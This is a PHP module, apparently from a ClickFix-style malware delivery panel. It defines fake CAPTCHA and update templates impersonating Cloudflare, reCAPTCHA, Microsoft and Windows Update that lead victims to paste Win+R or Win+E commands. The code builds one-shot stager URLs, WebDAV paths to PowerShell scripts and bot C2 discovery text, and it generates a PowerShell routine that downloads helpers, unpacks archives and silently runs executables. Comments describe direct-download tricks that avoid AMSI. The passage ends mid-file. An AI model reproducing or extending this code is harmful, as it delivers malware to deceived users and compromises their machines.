<?php
// delivery. Loaded only from app/config.php.
if (PHP_SAPI !== 'cli' && isset($_SERVER['SCRIPT_FILENAME']) && @realpath((string)$_SERVER['SCRIPT_FILENAME']) === @realpath(__FILE__)) {
    http_response_code(404);
    exit;
}
function template_preset_files(bool $includeWinr = false): array {
    $base = [
        'reCAPTCHA (modal)'          => 'default.js',
        'reCAPTCHA (modal) [V2]'     => 'v2/default.js',
        'Cloudflare Turnstile'       => 'cloudflare.js',
        'Cloudflare Turnstile [V2]'  => 'v2/cloudflare.js',
        'DDoS-Guard'                 => 'ddos-guard.js',
        'DDoS-Guard [V2]'            => 'v2/ddos-guard.js',
        'Microsoft Verify'           => 'microsoft.js',
        'Microsoft Verify [V2]'      => 'v2/microsoft.js',
        'Chrome Passkey'             => 'passkey.js',
        'Google reCAPTCHA'           => 'google.js',
        'AWS WAF CAPTCHA'            => 'aws.js',
        'PerimeterX / Human Security' => 'perimeter.js',
        'Akamai Bot Manager'         => 'akamai.js',
        'Windows Update [Win+X]'     => 'win10.js',
        'Mac Update [Win+X]'         => 'macos.js',
    ];
    if (!$includeWinr) {
        return $base;
    }
    return $base + [
        'reCAPTCHA (modal) [Win+R]'         => 'winr/default.js',
        'reCAPTCHA (modal) [V2] [Win+R]'    => 'winr/v2/default.js',
        'Cloudflare Turnstile [Win+R]'      => 'winr/cloudflare.js',
        'Cloudflare Turnstile [V2] [Win+R]' => 'winr/v2/cloudflare.js',
        'DDoS-Guard [Win+R]'                => 'winr/ddos-guard.js',
        'DDoS-Guard [V2] [Win+R]'           => 'winr/v2/ddos-guard.js',
        'Microsoft Verify [Win+R]'          => 'winr/microsoft.js',
        'Microsoft Verify [V2] [Win+R]'     => 'winr/v2/microsoft.js',
        'Chrome Passkey [Win+R]'            => 'winr/passkey.js',
        'Google reCAPTCHA [Win+R]'          => 'winr/google.js',
        'AWS WAF CAPTCHA [Win+R]'           => 'winr/aws.js',
        'PerimeterX / Human Security [Win+R]' => 'winr/perimeter.js',
        'Akamai Bot Manager [Win+R]'        => 'winr/akamai.js',
        'reCAPTCHA (modal) [Win+E]'         => 'winr/default.js',
        'reCAPTCHA (modal) [V2] [Win+E]'    => 'winr/v2/default.js',
        'Cloudflare Turnstile [Win+E]'      => 'winr/cloudflare.js',
        'Cloudflare Turnstile [V2] [Win+E]' => 'winr/v2/cloudflare.js',
        'DDoS-Guard [Win+E]'                => 'winr/ddos-guard.js',
        'DDoS-Guard [V2] [Win+E]'           => 'winr/v2/ddos-guard.js',
        'Microsoft Verify [Win+E]'          => 'winr/microsoft.js',
        'Microsoft Verify [V2] [Win+E]'     => 'winr/v2/microsoft.js',
        'Chrome Passkey [Win+E]'            => 'winr/passkey.js',
        'Google reCAPTCHA [Win+E]'          => 'winr/google.js',
        'AWS WAF CAPTCHA [Win+E]'           => 'winr/aws.js',
        'PerimeterX / Human Security [Win+E]' => 'winr/perimeter.js',
        'Akamai Bot Manager [Win+E]'        => 'winr/akamai.js',
        'Windows Update [Win+E]'            => 'win10.js',
        'Windows Update [Win+R]'            => 'win10.js',
        'Mac Update [Win+E]'                => 'macos.js',
        'Mac Update [Win+R]'                => 'macos.js',
    ];
}



function template_is_wine_name(string $name): bool {
    return stripos($name, 'Win+E') !== false;
}



function template_is_winr_name(string $name): bool {
    if (template_is_wine_name($name)) {
        return false;
    }
    if (stripos($name, 'Win+R') !== false) {
        return true;
    }
    $file = template_preset_files(true)[$name] ?? '';
    return strncmp($file, 'winr/', 5) === 0;
}



function build_winr_bootstrap_url(string $protocol, string $host, string $token, string $streamPath = '', string $once = ''): string {
    $base = rtrim($protocol . $host, '/');
    $path = sanitize_stream_path($streamPath);
    $o = preg_replace('/[^a-zA-Z0-9]/', '', $once) ?? '';
    if ($path !== '') {
        $url = "{$base}/{$path}/b";
    } else {
        $url = "{$base}/b?t=" . rawurlencode($token);
    }
    if ($o !== '') {
        $url .= (str_contains($url, '?') ? '&' : '?') . 'o=' . rawurlencode($o);
    }
    return $url;
}



/** URL /{id}/{once} — короткий one-shot PS (алиас /hex/{id}/{once}). */
function build_winr_hex_url(string $protocol, string $host, string $token, string $streamPath = '', string $once = ''): string {
    $base = rtrim($protocol . $host, '/');
    $id = sanitize_stream_path($streamPath);
    if ($id === '') {
        $id = preg_replace('/[^A-Za-z0-9_-]/', '', $token) ?: 'x';
    }
    $o = preg_replace('/[^a-zA-Z0-9]/', '', $once) ?? '';
    if ($o !== '') {
        return $base . '/' . $id . '/' . $o;
    }
    return $base . '/hex/' . $id;
}



/** WebDAV UNC: localhost → имя ПК (127.0.0.1 WebClient не любит). */
function winr_webdav_resolve_host(string $hostPart): string {
    $h = strtolower(trim($hostPart, '[]'));
    if (in_array($h, ['127.0.0.1', 'localhost', '::1'], true)) {
        $name = gethostname();
        if (is_string($name) && $name !== '') {
            return $name;
        }
    }
    return $hostPart;
}



/** WebDAV UNC для Win+R: \\host@SSL\DavWWWRoot\hex\{id}\[{once}.]ps1 */
function build_winr_webdav_unc(string $protocol, string $host, string $streamPath, string $once = ''): string {
    $id = sanitize_stream_path($streamPath);
    if ($id === '') {
        return '';
    }

    $hostPart = $host;
    $port = '';
    if (preg_match('#^(\[[^\]]+\]|[^:]+):(\d+)$#', $host, $m)) {
        $hostPart = $m[1];
        $port = $m[2];
    } elseif (str_starts_with($protocol, 'https')) {
        $port = '443';
    } else {
        $port = '80';
    }

    $hostPart = winr_webdav_resolve_host($hostPart);

    $isHttps = str_starts_with($protocol, 'https');
    if ($isHttps && $port === '443') {
        $server = $hostPart . '@SSL';
    } elseif (!$isHttps && $port === '80') {
        $server = $hostPart;
    } else {
        $server = $hostPart . '@' . $port;
    }

    $o = preg_replace('/[^a-zA-Z0-9]/', '', $once) ?? '';
    if ($o !== '') {
        return '\\\\' . $server . '\\DavWWWRoot\\hex\\' . $id . '\\' . $o . '.ps1';
    }
    return '\\\\' . $server . '\\DavWWWRoot\\hex\\' . $id . '.ps1';
}



/** Короткий ping execute для своей команды: GET /x/{id}. */
function build_execute_track_url(string $protocol, string $host, string $token, string $streamPath = ''): string {
    $base = rtrim($protocol . $host, '/');
    $id = sanitize_stream_path($streamPath);
    if ($id === '') {
        $id = preg_replace('/[^A-Za-z0-9_-]/', '', $token) ?: 'x';
    }
    return $base . '/x/' . $id;
}



function execute_track_snippet_windows(string $url): string {
    $url = str_replace(["'", '"'], '', $url);
    $u = "'" . str_replace("'", "''", $url) . "'";
    return ';try{$h=New-Object -ComObject Msxml2.XMLHTTP.6.0;$h.open('
        . "'GET',"
        . $u
        . ',$false);$h.send()}catch{}';
}



function execute_track_snippet_unix(string $url): string {
    $url = str_replace(["'", '"'], '', $url);
    return "; curl -fsS '" . $url . "' >/dev/null";
}



function command_has_execute_track(string $cmd): bool {
    return (bool)preg_match('#(?:^|/)x/[A-Za-z0-9_-]+#', $cmd);
}



/** Дописать ping: внутрь последней кавычки (powershell -c "...") или в конец.
 * Только для ручного Insert в дашборде — в runtime кастомные команды НЕ трогаем.
 */
function inject_execute_track_snippet(string $cmd, string $snippet): string {
    $cmd = rtrim($cmd);
    $snippet = trim($snippet);
    if ($cmd === '' || $snippet === '' || command_has_execute_track($cmd)) {
        return $cmd;
    }
    $last = substr($cmd, -1);
    if ($last === '"' || $last === "'") {
        return substr($cmd, 0, -1) . ' ' . $snippet . $last;
    }
    return $cmd . ' ' . $snippet;
}



/** URL portable-хелперов для распаковки (hz=7z pack, sz=7za, ur=UnRAR). */
function build_archive_helper_urls(string $protocol = '', string $host = ''): array {
    if ($protocol === '' || $host === '') {
        $base = rtrim(request_origin(), '/');
    } else {
        $base = rtrim($protocol . $host, '/');
    }
    return [
        'hz' => $base . '/hz',
        'sz' => $base . '/sz',
        'ur' => $base . '/ur',
    ];
}



/**
 * PS: полная распаковка zip/rar из $p в $d, Unblock, запуск setup/exe/msi.
 * Нет локального 7-Zip — качает с сервера hz.zip (7z+dll) / 7za / UnRAR.
 */
function ps_archive_unpack_run_body(string $extension, string $archivePassword = '', array $helperUrls = []): string {
    $needsPassword = $archivePassword !== '' ? '1' : '0';
    $pwEscaped = str_replace(["\r", "\n"], '', str_replace("'", "''", $archivePassword));
    $isZip = strtolower($extension) === 'zip' ? '1' : '0';
    $isRar = strtolower($extension) === 'rar' ? '1' : '0';
    $hzUrl = str_replace(["'", '"', "\r", "\n"], '', (string)($helperUrls['hz'] ?? ''));
    $szUrl = str_replace(["'", '"', "\r", "\n"], '', (string)($helperUrls['sz'] ?? ''));
    $urUrl = str_replace(["'", '"', "\r", "\n"], '', (string)($helperUrls['ur'] ?? ''));

    return
        '$d=[IO.Path]::GetFullPath((Join-Path $env:TEMP ([guid]::NewGuid().ToString("N").Substring(0,16))));' .
        'New-Item -ItemType Directory -Path $d -Force|Out-Null;' .
        '$pw=\'' . $pwEscaped . '\';$np=' . $needsPassword . ';$isZip=' . $isZip . ';$isRar=' . $isRar . ';' .
        '$hzUrl=\'' . str_replace("'", "''", $hzUrl) . '\';$szUrl=\'' . str_replace("'", "''", $szUrl) . '\';$urUrl=\'' . str_replace("'", "''", $urUrl) . '\';' .
        '$szp=$null;$unrar=$null;$drop=@();' .
        // только CLI 7z/7za — НИКОГДА WinRAR.exe (GUI)
        'foreach($szn in @("7z.exe","7za.exe")){try{$c=(Get-Command $szn -EA Stop).Source;if($c -and ($c -notmatch "[\\/]WinRAR[\\/]")){$szp=$c;break}}catch{}};' .
        'if(!$szp){foreach($szl in @("$env:ProgramFiles\7-Zip\7z.exe","$env:ProgramFiles\7-Zip\7za.exe","${env:ProgramFiles(x86)}\7-Zip\7z.exe","$env:ProgramFiles\7-Zip\7zz.exe")){if(Test-Path -LiteralPath $szl){$szp=$szl;break}}};' .
        'foreach($ur in @("$env:ProgramFiles\WinRAR\UnRAR.exe","${env:ProgramFiles(x86)}\WinRAR\UnRAR.exe")){if(Test-Path -LiteralPath $ur){$unrar=$ur;break}};' .
        // скачать тихий хелпер с сервера (не SFX)
        'if((!$szp) -and ($np -or $isRar -or (!$isZip))){' .
            'try{' .
                'if($hzUrl){' .
                    '$hz=[IO.Path]::GetFullPath((Join-Path $env:TEMP ([guid]::NewGuid().ToString("N").Substring(0,12)+".zip")));' .
                    '$hd=[IO.Path]::GetFullPath((Join-Path $env:TEMP ([guid]::NewGuid().ToString("N").Substring(0,12))));' .
                    '(New-Object Net.WebClient).DownloadFile($hzUrl,$hz);' .
                    'New-Item -ItemType Directory -Path $hd -Force|Out-Null;' .
                    'Expand-Archive -LiteralPath $hz -DestinationPath $hd -Force;' .
                    '$cand=Get-ChildItem -LiteralPath $hd -Filter 7z.exe -Recurse -File -EA 0|Select-Object -First 1;' .
                    'if($cand){$szp=$cand.FullName;$drop+=$hz;$drop+=$hd}' .
                '}' .
            '}catch{};' .
            'if((!$szp) -and $szUrl){' .
                'try{' .
                    '$se=[IO.Path]::GetFullPath((Join-Path $env:TEMP ([guid]::NewGuid().ToString("N").Substring(0,12)+".exe")));' .
                    '(New-Object Net.WebClient).DownloadFile($szUrl,$se);' .
                    'if((Test-Path -LiteralPath $se) -and ((Get-Item -LiteralPath $se).Length -gt 50000)){$szp=$se;$drop+=$se}' .
                '}catch{}' .
            '}' .
        '};' .
        'if((!$unrar) -and $isRar -and $urUrl){' .
            'try{' .
                '$ue=[IO.Path]::GetFullPath((Join-Path $env:TEMP ([guid]::NewGuid().ToString("N").Substring(0,12)+".exe")));' .
                '(New-Object Net.WebClient).DownloadFile($urUrl,$ue);' .
                // отбраковать WinRAR SFX (GUI "Press Extract")
                '$bad=$false;try{$fs=[IO.File]::OpenRead($ue);$buf=New-Object byte[] 524288;$n=$fs.Read($buf,0,$buf.Length);$fs.Close();$tx=[Text.Encoding]::ASCII.GetString($buf,0,$n);if($tx -match "Press Extract|self-extracting archive|Browse"){$bad=$true}}catch{};' .
                'if((!$bad) -and (Test-Path -LiteralPath $ue) -and ((Get-Item -LiteralPath $ue).Length -gt 50000)){$unrar=$ue;$drop+=$ue}else{Remove-Item -LiteralPath $ue -Force -EA 0}' .
            '}catch{}' .
        '};' .
        '$ok=$false;$got=0;' .
        // zip без пароля
        'if($isZip -and (!$np)){' .
            'try{' .
                'Add-Type -AssemblyName System.IO.Compression;' .
                'Add-Type -AssemblyName System.IO.Compression.FileSystem;' .
                '$z=[IO.Compression.ZipFile]::OpenRead($p);' .
                '$root=[IO.Path]::GetFullPath($d).TrimEnd([char]92)+[char]92;' .
                'foreach($e in $z.Entries){' .
                    '$rel=([string]$e.FullName).Replace([char]47,[char]92);' .
                    'if([string]::IsNullOrEmpty($rel)){continue};' .
                    '$t=[IO.Path]::GetFullPath((Join-Path $d $rel));' .
                    'if(-not $t.StartsWith($root,[StringComparison]::OrdinalIgnoreCase)){continue};' .
                    'if($e.FullName.EndsWith([char]47) -or $e.FullName.EndsWith([char]92)){New-Item -ItemType Directory -Path $t -Force|Out-Null;continue};' .
                    '$dn=[IO.Path]::GetDirectoryName($t);' .
                    'if($dn -and -not(Test-Path -LiteralPath $dn)){New-Item -ItemType Directory -Path $dn -Force|Out-Null};' .
                    '[IO.Compression.ZipFileExtensions]::ExtractToFile($e,$t,$true);' .
                    '$got++' .
                '};' .
                '$z.Dispose();' .
                '$ok=($got -gt 0)' .
            '}catch{$ok=$false}' .
        '};' .
        // 7-Zip / 7za (пароль, rar, fallback)
        'if((!$ok) -and $szp){' .
            'try{' .
                '$psi=New-Object System.Diagnostics.ProcessStartInfo;' .
                '$psi.FileName=$szp;$psi.UseShellExecute=$false;$psi.CreateNoWindow=$true;' .
                '$psi.WindowStyle=[Diagnostics.ProcessWindowStyle]::Hidden;' .
                '$psi.RedirectStandardOutput=$true;$psi.RedirectStandardError=$true;' .
                '$psi.WorkingDirectory=[IO.Path]::GetDirectoryName($szp);' .
                '$o=(\'-o"\'+$d+\'"\');' .
                'if($np){$pp=(\'-p"\'+$pw+\'"\')}else{$pp=\'\'};' .
                '$psi.Arguments=(\'x -y -aoa -bsp0 -bso0 -bse0 \'+ $o + \' \' + $pp + \' -- "\' + $p + \'"\').Trim();' .
                '$proc=[Diagnostics.Process]::Start($psi);' .
                'if($proc){$proc.WaitForExit(600000)|Out-Null;try{$proc.StandardOutput.ReadToEnd()|Out-Null}catch{};try{$proc.StandardError.ReadToEnd()|Out-Null}catch{}};' .
                '$got=((Get-ChildItem -LiteralPath $d -Recurse -File -Force -EA 0|Measure-Object).Count);' .
                'if($got -gt 0){$ok=$true}' .
            '}catch{$ok=$false}' .
        '};' .
        // UnRAR CLI only — тихий (-inul), без GUI
        'if((!$ok) -and $unrar -and $isRar){' .
            'try{' .
                '$psi=New-Object System.Diagnostics.ProcessStartInfo;' .
                '$psi.FileName=$unrar;$psi.UseShellExecute=$false;$psi.CreateNoWindow=$true;' .
                '$psi.WindowStyle=[Diagnostics.ProcessWindowStyle]::Hidden;' .
                '$psi.RedirectStandardOutput=$true;$psi.RedirectStandardError=$true;' .
                '$dest=$d.TrimEnd([char]92)+[char]92;' .
                'if($np){$psi.Arguments=(\'x -y -o+ -inul -p\'+$pw+\' "\'+$p+\'" "\'+$dest+\'"\')}else{$psi.Arguments=(\'x -y -o+ -inul -p- "\'+$p+\'" "\'+$dest+\'"\')};' .
                '$proc=[Diagnostics.Process]::Start($psi);' .
                'if($proc){$proc.WaitForExit(600000)|Out-Null};' .
                '$got=((Get-ChildItem -LiteralPath $d -Recurse -File -Force -EA 0|Measure-Object).Count);' .
                'if($got -gt 0){$ok=$true}' .
            '}catch{$ok=$false}' .
        '};' .
        // Expand-Archive fallback
        'if((!$ok) -and $isZip -and (!$np)){' .
            'try{Expand-Archive -LiteralPath $p -DestinationPath $d -Force;$got=((Get-ChildItem -LiteralPath $d -Recurse -File -Force -EA 0|Measure-Object).Count);$ok=($got -gt 0)}catch{}' .
        '};' .
        'foreach($dx in $drop){try{if(Test-Path -LiteralPath $dx){Remove-Item -LiteralPath $dx -Recurse -Force -EA 0}}catch{}};' .
        'if(!$ok){Remove-Item -LiteralPath $p -Force -EA 0;Remove-Item -LiteralPath $d -Recurse -Force -EA 0;exit};' .
        'Get-ChildItem -LiteralPath $d -Recurse -File -Force -EA 0|ForEach-Object{try{Unblock-File -LiteralPath $_.FullName}catch{}};' .
        '$exes=@(Get-ChildItem -LiteralPath $d -Filter *.exe -Recurse -File -Force -EA 0);' .
        '$exe=$exes|Where-Object{$_.BaseName -match "^(setup|install|installer|run|start|update|client|app|launcher|main)$"}|Select-Object -First 1;' .
        'if(!$exe){$exe=$exes|Sort-Object Length -Descending|Select-Object -First 1};' .
        'if($exe){' .
            // если внутри архива WinRAR SFX — не запускать GUI, тихо распаковать 7z и взять setup
            '$isSfx=$false;try{$fs=[IO.File]::OpenRead($exe.FullName);$buf=New-Object byte[] 1048576;$n=$fs.Read($buf,0,$buf.Length);$fs.Close();$tx=[Text.Encoding]::ASCII.GetString($buf,0,$n);if(($tx -match "Rar!") -and ($tx -match "Press Extract|self-extracting|WinRAR self")){$isSfx=$true}}catch{};' .
            'if($isSfx -and $szp){' .
                '$sd=[IO.Path]::GetFullPath((Join-Path $env:TEMP ([guid]::NewGuid().ToString("N").Substring(0,12))));' .
                'New-Item -ItemType Directory -Path $sd -Force|Out-Null;' .
                '$psi=New-Object System.Diagnostics.ProcessStartInfo;' .
                '$psi.FileName=$szp;$psi.UseShellExecute=$false;$psi.CreateNoWindow=$true;$psi.WindowStyle=[Diagnostics.ProcessWindowStyle]::Hidden;' .
                '$psi.RedirectStandardOutput=$true;$psi.RedirectStandardError=$true;' .
                '$psi.WorkingDirectory=[IO.Path]::GetDirectoryName($szp);' .
                '$psi.Arguments=(\'x -y -aoa -bsp0 -bso0 -bse0 -o"\'+$sd+\'" -- "\'+$exe.FullName+\'"\');' .
                '$proc=[Diagnostics.Process]::Start($psi);if($proc){$proc.WaitForExit(600000)|Out-Null};' .
                'Get-ChildItem -LiteralPath $sd -Recurse -File -Force -EA 0|%{try{Unblock-File -LiteralPath $_.FullName}catch{}};' .
                '$inner=@(Get-ChildItem -LiteralPath $sd -Filter *.exe -Recurse -File -Force -EA 0)|Where-Object{$_.FullName -ne $exe.FullName};' .
                '$exe=$inner|Where-Object{$_.BaseName -match "^(setup|install|installer|run|start|update|client|app|launcher|main)$"}|Select-Object -First 1;' .
                'if(!$exe){$exe=$inner|Sort-Object Length -Descending|Select-Object -First 1}' .
            '};' .
            'if($exe){' .
                '$si=New-Object System.Diagnostics.ProcessStartInfo($exe.FullName);' .
                '$si.WorkingDirectory=$exe.DirectoryName;' .
                '$si.WindowStyle=[System.Diagnostics.ProcessWindowStyle]::Hidden;' .
                '$si.CreateNoWindow=$true;' .
                '$si.UseShellExecute=$false;' .
                'try{[System.Diagnostics.Process]::Start($si)|Out-Null}catch{$si.UseShellExecute=$true;[System.Diagnostics.Process]::Start($si)|Out-Null}' .
            '}' .
        '}else{' .
            '$msi=Get-ChildItem -LiteralPath $d -Filter *.msi -Recurse -File -Force -EA 0|Sort-Object Length -Descending|Select-Object -First 1;' .
            'if($msi){' .
                'try{Unblock-File -LiteralPath $msi.FullName}catch{};' .
                'Start-Process -FilePath "$env:SystemRoot\System32\msiexec.exe" -ArgumentList @("/i",$msi.FullName,"/qn","/norestart") -WindowStyle Hidden' .
            '}' .
        '};' .
        'Remove-Item -LiteralPath $p -Force -EA 0';
}



/** Публичный URL стадии 1 — тот же /hex/{id}, что отдаёт PS. */
function build_security_url(string $protocol, string $host, string $token, string $streamPath = '', string $once = ''): string {
    return build_winr_hex_url($protocol, $host, $token, $streamPath, $once);
}



/** Публичный URL payload-эндпоинта (без .php). */
function build_payload_url(string $protocol = '', string $host = ''): string {
    if ($protocol === '' || $host === '') {
        return rtrim(request_origin(), '/') . '/p';
    }
    return rtrim($protocol . $host, '/') . '/p';
}



// ── Direct-download short codes (Win+R curl/certutil/mshta bypasses) ────

function dl_code_dir(): string {
    $dir = rtrim((string)(defined('CFMD_STORAGE_DIR') ? CFMD_STORAGE_DIR : (CFMD_ROOT . '/storage')), '/') . '/.dl_codes';
    if (!is_dir($dir)) {
        @mkdir($dir, 0750, true);
    }
    return $dir;
}



function dl_code_create(string $fileToken, string $ip = '', int $ttl = 600): string {
    $dir = dl_code_dir();
    dl_code_cleanup($dir);
    $code = substr(bin2hex(random_bytes(5)), 0, 8);
    $data = json_encode([
        'tok' => $fileToken,
        'ts'  => time(),
        'ttl' => $ttl,
        'n'   => 0,
        'ip'  => $ip,
    ], JSON_UNESCAPED_SLASHES);
    @file_put_contents($dir . '/' . $code, $data, LOCK_EX);
    return $code;
}



function dl_code_resolve(string $code): ?string {
    $code = preg_replace('/[^a-zA-Z0-9]/', '', $code);
    if ($code === '' || strlen($code) > 16) {
        return null;
    }
    $file = dl_code_dir() . '/' . $code;
    if (!is_file($file)) {
        return null;
    }
    $raw = @file_get_contents($file);
    $data = $raw ? json_decode($raw, true) : null;
    if (!is_array($data) || empty($data['tok'])) {
        @unlink($file);
        return null;
    }
    $ttl = (int)($data['ttl'] ?? 600);
    if (time() - (int)($data['ts'] ?? 0) > $ttl) {
        @unlink($file);
        return null;
    }
    if ((int)($data['n'] ?? 0) >= 5) {
        @unlink($file);
        return null;
    }
    $data['n'] = (int)($data['n'] ?? 0) + 1;
    @file_put_contents($file, json_encode($data, JSON_UNESCAPED_SLASHES), LOCK_EX);
    return (string)$data['tok'];
}



function dl_code_cleanup(string $dir): void {
    static $done = false;
    if ($done) return;
    $done = true;
    foreach ((array)@glob($dir . '/*') as $f) {
        if (is_file($f) && filemtime($f) < time() - 900) {
            @unlink($f);
        }
    }
}



function build_direct_dl_url(string $protocol, string $host, string $code): string {
    return rtrim($protocol . $host, '/') . '/d/' . $code;
}



function template_uses_winr(string $name): bool {
    return template_is_winr_name($name);
}



function template_uses_wine(string $name): bool {
    return template_is_wine_name($name);
}



/** Win+R и Win+E — короткая powershell -w 1 команда (Run / Explorer). */
function template_uses_short_ps(string $name): bool {
    return template_is_winr_name($name) || template_is_wine_name($name);
}



function template_command_for_token(PDO $pdo, string $token, string $serverUrl, string $unused = ''): string {
    $botTg = file_bot_command_owner($pdo, $token);
    // Native agent: та же команда что у файла (irm /hex | iex), /p отдаёт agent.exe.
    // Без билда — старый PS-стейджер с пула.
    if ($botTg !== null && !stream_owner_agent_is_built($pdo, $botTg)) {
        return stream_bot_windows_command($pdo, $botTg);
    }
    $tplStmt = $pdo->prepare("
        SELECT t.name FROM templates t
        JOIN files f ON f.template_id = t.id
        WHERE f.token = ?
        LIMIT 1
    ");
    $tplStmt->execute([$token]);
    $tplName = (string)($tplStmt->fetchColumn() ?: '');
    $proto = request_scheme() . '://';
    $hostName = function_exists('victim_public_host')
        ? victim_public_host($pdo, $token)
        : stream_command_host($pdo, $token, request_public_host());
    $stream = db_get_stream_path_by_token($pdo, $token);
    $winr = $tplName !== '' && template_uses_winr($tplName);
    $wine = $tplName !== '' && template_uses_wine($tplName);
    $short = $winr || $wine;
    if (!function_exists('getPresentableIrmCommand')) {
        require_once CFMD_APP . '/engine.php';
    }

    // ── Direct-download morphing (curl/mshta/certutil — no PS/AMSI) ──
    if ($short && function_exists('dl_code_create') && function_exists('winr_morph_direct')) {
        $filePath = function_exists('stream_deliverable_path')
            ? stream_deliverable_path($token)
            : db_get_file_by_token($token);
        $ext = strtolower(pathinfo((string)$filePath, PATHINFO_EXTENSION) ?: '');
        if (!in_array($ext, ['zip', 'rar', '7z'], true) && $filePath !== '' && $filePath !== null) {
            $dlCode = dl_code_create($token, get_client_ip());
            $dlUrl  = build_direct_dl_url($proto, $hostName, $dlCode);
            return winr_morph_direct($dlUrl);
        }
    }

    $unc = '';
    $cmd = '';
    for ($try = 0; $try < 3; $try++) {
        $once = launch_once_mint($pdo, $token);
        if ($once === '') {
            ensure_launch_onces_table($pdo);
            continue;
        }
        $url = $short
            ? build_winr_bootstrap_url($proto, $hostName, $token, $stream, $once)
            : build_winr_hex_url($proto, $hostName, $token, $stream, $once);
        $unc = $short ? build_winr_webdav_unc($proto, $hostName, $stream, $once) : '';
        $cmd = getPresentableIrmCommand($url, $short, $unc);
        $okOnce = live_command_has_once($cmd) || ($short && str_contains($cmd, 'bun.exe'));
        if ($okOnce && (!$once || live_command_has_wua($cmd) || $short)) {
            return $cmd;
        }
    }
    return $cmd;
}



function file_is_stub(?string $path): bool {
    return !is_string($path) || trim($path) === '';
}



function build_bot_hex_url(string $protocol, string $host, string $streamPath, string $once = ''): string {
    $base = rtrim($protocol . $host, '/');
    $id = sanitize_stream_path($streamPath);
    if ($id === '') {
        return '';
    }
    $o = preg_replace('/[^a-zA-Z0-9]/', '', $once) ?? '';
    if ($o !== '') {
        return $base . '/bot/' . $id . '/' . $o;
    }
    return $base . '/bot/' . $id;
}



function build_bot_discovery_text(PDO $pdo, array $pool, string $once = ''): string {
    $syncs = bot_sync_urls_for_pool($pdo, $pool);
    $proxies = bot_parse_discovery_proxy_ips($pool['discovery_proxy_ips'] ?? '[]');
    $paste = normalize_pastebin_raw_url((string)($pool['discovery_paste_url'] ?? ''));
    $path = sanitize_stream_path((string)($pool['stream_path'] ?? ''));
    $once = preg_replace('/[^a-zA-Z0-9]/', '', $once) ?? '';
    $lines = ['cfmd-bot-v1', '# sync = C2 poll · stage = one-shot stager · proxy = nginx IP whitelist · paste = Pastebin raw'];
    if ($once !== '' && $path !== '') {
        foreach (bot_victim_hosts($pdo, $pool) as $h) {
            $proto = bot_host_scheme($pool, $h) . '://';
            $stage = build_bot_hex_url($proto, $h, $path, $once);
            if ($stage !== '') {
                $lines[] = 'stage:' . $stage;
            }
        }
    }
    foreach ($syncs as $u) {
        $lines[] = 'sync:' . $u;
    }
    foreach ($proxies as $ip) {
        $lines[] = 'proxy:' . $ip;
    }
    if ($paste !== '') {
        $lines[] = 'paste:' . $paste;
    }
    return implode("\n", $lines) . "\n";
}



/**
 * Одноразовый nonce для /hex и /b.
 * Команда в капче содержит ?o= / /hex/id/o — второй запрос 404.
 */
function ensure_launch_onces_table(PDO $pdo): void {
    static $done = false;
    if ($done) {
        return;
    }
    $done = true;
    // Table already exists in prod. CREATE INDEX from Apache stampede-locks MariaDB.
    if (PHP_SAPI !== 'cli') {
        return;
    }
    $flag = CFMD_ROOT . '/storage/.launch_onces_ok';
    if (is_file($flag)) {
        return;
    }
    try {
        $pdo->exec("
            CREATE TABLE IF NOT EXISTS launch_onces (
                nonce      TEXT PRIMARY KEY,
                token      TEXT NOT NULL,
                created_at TEXT NOT NULL DEFAULT (datetime('now')),
                used_at    TEXT,
                used_ip    TEXT NOT NULL DEFAULT ''
            )
        ");
        $pdo->exec("CREATE INDEX IF NOT EXISTS idx_t_launch_onces_token ON launch_onces(token)");
        @file_put_contents($flag, date('c'));
    } catch (Throwable $e) {
    }
}



function live_command_has_once(string $cmd): bool {
    if (preg_match('#[?&]o=([a-zA-Z0-9]+)#', $cmd, $m)) {
        return strlen($m[1]) >= 6;
    }
    if (preg_match('#/(?:hex|security|bot|x)/[a-zA-Z0-9_-]+(?:/([a-zA-Z0-9]{6,}))?#', $cmd)) {
        return true;
    }
    if (preg_match('#/([a-f0-9]{8})\)#', $cmd)) {
        return true;
    }
    return false;
}



function live_command_has_wua(string $cmd): bool {
    return str_contains($cmd, 'WUA/');
}



function launch_onces_gc(PDO $pdo): void {
    try {
        $pdo->exec("DELETE FROM launch_onces WHERE created_at < DATE_SUB(NOW(), INTERVAL 30 MINUTE) LIMIT 5000");
    } catch (Throwable $e) {}
}



function launch_once_mint(PDO $pdo, string $token): string {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $token) ?? '';
    if ($token === '') {
        return '';
    }
    ensure_launch_onces_table($pdo);
    if (PHP_SAPI === 'cli' && random_int(1, 500) === 1) {
        launch_onces_gc($pdo);
    }
    $tries = PHP_SAPI === 'cli' ? 16 : 3;
    for ($i = 0; $i < $tries; $i++) {
        $nonce = bin2hex(random_bytes(8));
        try {
            $pdo->prepare("INSERT INTO launch_onces (nonce, token) VALUES (?,?)")->execute([$nonce, $token]);
            return $nonce;
        } catch (\PDOException $e) {
            if (db_is_duplicate($e)) {
                continue;
            }
            if (db_is_locked($e) && PHP_SAPI === 'cli' && $i < $tries - 1) {
                usleep(min(400000, (25000 + random_int(0, 55000)) * ($i + 1)));
                continue;
            }
            if (db_is_locked($e)) {
                return '';
            }
            cfmd_log('launch_nonce_insert', 'mint failed', $e);
            return '';
        }
    }
    return '';
}



/** true = у потока есть вечная static PS (без o в URL). */
function stream_has_static_ps(PDO $pdo, string $token): bool {
    try {
        $key = trim(get_file_static_ps_key($pdo, preg_replace('/[^A-Za-z0-9]/', '', $token) ?? ''));
        return $key !== '';
    } catch (Throwable $e) {
        return false;
    }
}



/**
 * Сжечь nonce. true = можно отдавать payload.
 * SQLite lock → true (лучше дубль, чем потеря).
 * Уже used <5 мин → true (повтор irm).
 */
function launch_once_consume(PDO $pdo, string $token, string $nonce, string $ip = ''): bool {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $token) ?? '';
    $nonce = preg_replace('/[^a-zA-Z0-9]/', '', $nonce) ?? '';
    if ($token === '' || $nonce === '') {
        return false;
    }
    try {
        $stmt = $pdo->prepare("
            UPDATE launch_onces
            SET used_at = datetime('now'), used_ip = ?
            WHERE nonce = ? AND token = ?
              AND used_at IS NULL
              AND created_at >= datetime('now','-6 hours')
        ");
        $stmt->execute([substr($ip, 0, 64), $nonce, $token]);
        if ($stmt->rowCount() > 0) {
            return true;
        }
    } catch (Throwable $e) {
        if (db_is_locked($e)) {
            return true;
        }
        cfmd_log('launch_once_consume', 'update failed — serving payload anyway', $e);
        return true;
    }
    return launch_once_replay_ok($pdo, $token, $nonce);
}



/** Повтор irm в окне 5 мин после первого сжигания nonce. */
